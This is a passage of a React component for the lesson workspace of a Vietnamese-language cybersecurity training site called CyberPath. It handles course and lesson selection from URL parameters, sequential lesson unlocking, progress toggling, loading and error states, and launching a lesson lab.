    fetchCoursesFromApi,
    fetchUserEnrollments,
    fetchCourseDetails,
    fetchQuizSummary,
    toggleLesson,
    isLessonUnlocked,
    launchLessonLab,
  } = useLearningStore.getState()

  const [togglingLessonId, setTogglingLessonId] = useState(null)
  const [isMobileNavOpen, setIsMobileNavOpen] = useState(false)
  const mobileTriggerRef = useRef(null)

  useEffect(() => {
    if (!isInitializing) {
      fetchCoursesFromApi(audience)
    }
  }, [fetchCoursesFromApi, audience, isInitializing])

  useEffect(() => {
    if (catalogReady && isAuthenticated) {
      fetchUserEnrollments()
    }
  }, [catalogReady, isAuthenticated, fetchUserEnrollments])

  const courseParam = searchParams.get("course") || ""
  const lessonParam = searchParams.get("lesson") || ""
  const rawTab = searchParams.get("tab") || "theory"
  const activeTab = VALID_TABS.has(rawTab) ? rawTab : "theory"

  const course = useMemo(() => {
    if (!catalogReady || !courseParam) return null
    const needle = courseParam.trim().toLowerCase()
    return (
      courses.find(
        (c) =>
          c.id?.toLowerCase() === needle ||
          String(c.backendId || "") === courseParam.trim() ||
          c.code?.toLowerCase() === needle
      ) || null
    )
  }, [catalogReady, courseParam, courses])

  useEffect(() => {
    if (catalogReady && course && !course.lessonsLoaded && isNumericId(course.backendId)) {
      fetchCourseDetails(course.id)
    }
  }, [catalogReady, course, fetchCourseDetails])

  useEffect(() => {
    if (catalogReady && isAuthenticated && course && isNumericId(course.backendId)) {
      fetchQuizSummary(course.id, course.backendId)
    }
  }, [catalogReady, isAuthenticated, course, fetchQuizSummary])

  const { lesson, lessonIndex } = useMemo(() => {
    if (!course || !Array.isArray(course.syllabus) || course.syllabus.length === 0) {
      return { lesson: null, lessonIndex: 0 }
    }

    const completed = completedLessons[course.id] || []
    let targetIndex = -1

    if (lessonParam) {
      const needle = lessonParam.trim().toLowerCase()
      targetIndex = course.syllabus.findIndex(
        (s) =>
          s.id?.toLowerCase() === needle ||
          s.slug?.toLowerCase() === needle ||
          s.backendSlug?.toLowerCase() === needle ||
          String(s.backendId || "") === lessonParam.trim()
      )
    }

    if (targetIndex === -1) {
      targetIndex = course.syllabus.findIndex((s) => !completed.includes(s.id))
      if (targetIndex === -1) targetIndex = 0
    }

    return {
      lesson: course.syllabus[targetIndex] || null,
      lessonIndex: targetIndex,
    }
  }, [course, lessonParam, completedLessons])

  // Title coordination (Requirement 4)
  useEffect(() => {
    if (course && lesson) {
      document.title = `${lesson.title} — ${course.title} | CyberPath`
    } else if (course) {
      document.title = `${course.title} | CyberPath`
    } else {
      document.title = "Không gian học tập | CyberPath"
    }
  }, [course, lesson])

  const updateWorkspaceUrl = (nextCourseId, nextLessonId, nextTab = "theory") => {
    const params = new URLSearchParams()
    if (nextCourseId) params.set("course", nextCourseId)
    if (nextLessonId) params.set("lesson", nextLessonId)
    if (nextTab && VALID_TABS.has(nextTab)) params.set("tab", nextTab)
    setSearchParams(params)
  }

  const handleTabChange = (nextTab) => {
    if (!course || !lesson || !VALID_TABS.has(nextTab)) return
    updateWorkspaceUrl(course.id, lesson.id, nextTab)
  }

  const handleSelectLesson = (targetLessonId, targetIdx) => {
    if (!course) return
    if (targetIdx > 0 && !isLessonUnlocked(course.id, targetIdx)) {
      const prev = course.syllabus[targetIdx - 1]
      useNotificationStore.getState().warning(
        "Bài học đang bị khóa",
        `Bạn cần hoàn thành bài trước: "${prev?.title || "Bài trước"}" để mở khóa bài học này.`
      )
      return
    }
    updateWorkspaceUrl(course.id, targetLessonId, "theory")
  }

  const handleToggleLesson = async (targetLessonId) => {
    if (!course || togglingLessonId) return
    setTogglingLessonId(targetLessonId)
    try {
      await toggleLesson(course.id, targetLessonId)
    } finally {
      setTogglingLessonId(null)
    }
  }

  const handlePrevLesson = () => {
    if (!course || lessonIndex <= 0) return
    const prev = course.syllabus[lessonIndex - 1]
    if (prev) updateWorkspaceUrl(course.id, prev.id, "theory")
  }

  const handleNextLesson = async () => {
    if (!course || !lesson) return
    const currentDone = (completedLessons[course.id] || []).includes(lesson.id)
    if (!currentDone) {
      setTogglingLessonId(lesson.id)
      try {
        const ok = await toggleLesson(course.id, lesson.id)
        if (!ok) return
      } finally {
        setTogglingLessonId(null)
      }
    }

    if (lessonIndex < course.syllabus.length - 1) {
      const next = course.syllabus[lessonIndex + 1]
      if (next) updateWorkspaceUrl(course.id, next.id, "theory")
    } else {
      useNotificationStore
        .getState()
        .success(
          "Hoàn tất toàn bộ bài học trong chuyên đề",
          `Bạn đã hoàn thành 100% giáo trình ${course.code}. Hãy mở Đề cương & Capstone tại Danh mục học phần để bảo vệ đồ án.`
        )
    }
  }

  const handleUnlockRedirect = () => {
    if (!course || !course.syllabus?.length) return
    const completed = completedLessons[course.id] || []
    let fallbackIdx = course.syllabus.findIndex(
      (s, idx) => !completed.includes(s.id) && isLessonUnlocked(course.id, idx)
    )
    if (fallbackIdx === -1) fallbackIdx = 0
    const target = course.syllabus[fallbackIdx]
    if (target) updateWorkspaceUrl(course.id, target.id, "theory")
  }

  // 1. Loading Skeleton State
  if (!catalogReady || (course && loadingCourseIds[course.id] && !course.syllabus?.length)) {
    return <WorkspaceSkeleton />
  }

  // 2. Error State (if syncStatus explicitly failed with no courses)
  if (syncStatus === "error" && courses.length === 0) {
    return (
      <div className="max-w-3xl mx-auto px-4 sm:px-6 py-12">
        <div
          role="alert"
          className="p-6 rounded-xl bg-t-crit-bg border border-t-crit/25 space-y-3 text-sm"
        >
          <div className="flex items-center gap-2 font-mono-tech font-semibold text-t-crit">
            <AlertTriangle className="w-4 h-4 shrink-0" />
            <span>Không thể tải dữ liệu không gian học tập</span>
          </div>
          <p className="text-xs text-t-text leading-relaxed">
            {syncError || "Đã xảy ra lỗi khi kết nối máy chủ. Vui lòng thử lại."}
          </p>
          <button
            type="button"
            onClick={() => fetchCoursesFromApi(audience)}
            className="px-4 py-2 rounded-lg bg-t-surface border border-t-border hover:border-t-accent text-t-text text-xs font-semibold inline-flex items-center gap-1.5 cursor-pointer"
          >
            <RotateCcw className="w-3.5 h-3.5" />
            <span>Thử lại</span>
          </button>
        </div>
      </div>
    )
  }

  // 3. Empty / Missing Course or Not Found State + CTA
  if (!courseParam || !course) {
    return (
      <div className="max-w-4xl mx-auto px-4 sm:px-6 py-12 space-y-6">
        <div className="p-8 rounded-2xl bg-t-surface border border-t-border text-center space-y-4 shadow-xs">
          <BookOpen className="w-9 h-9 text-t-accent mx-auto" />
          <div className="space-y-1.5">
            <h1 className="font-serif-editorial text-xl sm:text-2xl font-medium text-t-text">
              {!courseParam
                ? "Chọn học phần để bắt đầu học tập"
                : "Không tìm thấy học phần yêu cầu"}
            </h1>
            <p className="text-xs sm:text-sm text-t-text-3 max-w-lg mx-auto leading-relaxed">
              {!courseParam
                ? "Hãy chọn một học phần bên dưới hoặc quay lại danh mục giáo trình để mở không gian học chuyên sâu."
                : "Liên kết học phần không tồn tại hoặc đã thay đổi mã định danh. Vui lòng chọn học phần từ danh mục."}
            </p>
          </div>
          <div>
            <Link
              to="/learning"
              className="inline-flex items-center gap-2 px-4 py-2.5 rounded-lg bg-t-accent hover:bg-t-accent-hover text-white text-xs font-semibold transition-colors"
            >
              <ArrowLeft className="w-3.5 h-3.5" />
              <span>Quay lại Danh mục Học phần</span>
            </Link>
          </div>
        </div>

        {courses.length > 0 && (
          <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
            {courses.slice(0, 4).map((c) => (
              <Link
                key={c.id}
                to={`/learning/workspace?course=${encodeURIComponent(c.id)}`}
                className="p-4 rounded-xl bg-t-surface border border-t-border hover:border-t-accent transition-colors space-y-1.5"
              >
                <span className="inline-block px-2 py-0.5 rounded text-[10px] font-mono-tech font-semibold bg-t-accent-bg text-t-accent border border-t-accent/25">
                  {c.code}
                </span>
                <h2 className="text-sm font-semibold text-t-text line-clamp-2 break-words">
                  {c.title}
                </h2>
                <p className="text-xs text-t-text-3 line-clamp-2">{c.description}</p>
              </Link>
            ))}
          </div>
        )}
      </div>
    )
  }

  // 4. Course has no lessons
  if (!lesson) {
    return (
      <div className="max-w-3xl mx-auto px-4 sm:px-6 py-12">
        <div className="p-8 rounded-2xl bg-t-surface border border-t-border text-center space-y-4">
          <BookOpen className="w-9 h-9 text-t-text-3 mx-auto" />
          <div className="space-y-1.5">
            <h1 className="font-serif-editorial text-xl font-medium text-t-text">
              {course.title}
            </h1>
            <p className="text-xs sm:text-sm text-t-text-3">
              Học phần này hiện đang cập nhật danh sách bài giảng. Vui lòng quay lại sau.
            </p>
          </div>
          <Link
            to="/learning"
            className="inline-flex items-center gap-2 px-4 py-2 rounded-lg bg-t-accent hover:bg-t-accent-hover text-white text-xs font-semibold"
          >
            <ArrowLeft className="w-3.5 h-3.5" />
            <span>Quay lại Danh mục Học phần</span>
          </Link>
        </div>
      </div>
    )
  }

  // 5. Loaded Workspace State
  const completedList = completedLessons[course.id] || []
  const isDone = completedList.includes(lesson.id)
  const isLocked = lessonIndex > 0 && !isLessonUnlocked(course.id, lessonIndex)

  return (
    <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8 py-6 sm:py-8">
      <div className="flex flex-col lg:flex-row gap-6 items-start">
        <LessonWorkspaceNav
          course={course}
          activeLessonId={lesson.id}
          completedList={completedList}
          quizResults={quizResults}
          isLessonUnlocked={isLessonUnlocked}
          togglingLessonId={togglingLessonId}
          onSelectLesson={handleSelectLesson}
          onToggleLesson={handleToggleLesson}
          isMobileOpen={isMobileNavOpen}
          onCloseMobile={() => setIsMobileNavOpen(false)}
          mobileTriggerRef={mobileTriggerRef}
        />

        <WorkspaceMainContent
          key={`${course.id}:${lesson.id}`}
          course={course}
          lesson={lesson}
          lessonIndex={lessonIndex}
          totalLessons={course.syllabus.length}
          activeTab={activeTab}
          onTabChange={handleTabChange}
          isDone={isDone}
          isLocked={isLocked}
          togglingLessonId={togglingLessonId}
          onToggleLesson={handleToggleLesson}
          onNextLesson={handleNextLesson}
          onPrevLesson={handlePrevLesson}
          onUnlockRedirect={handleUnlockRedirect}
          onLaunchLab={() => launchLessonLab(course.labId)}
          onOpenMobileNav={() => setIsMobileNavOpen(true)}
          mobileTriggerRef={mobileTriggerRef}
        />
      </div>
    </div>
  )
}
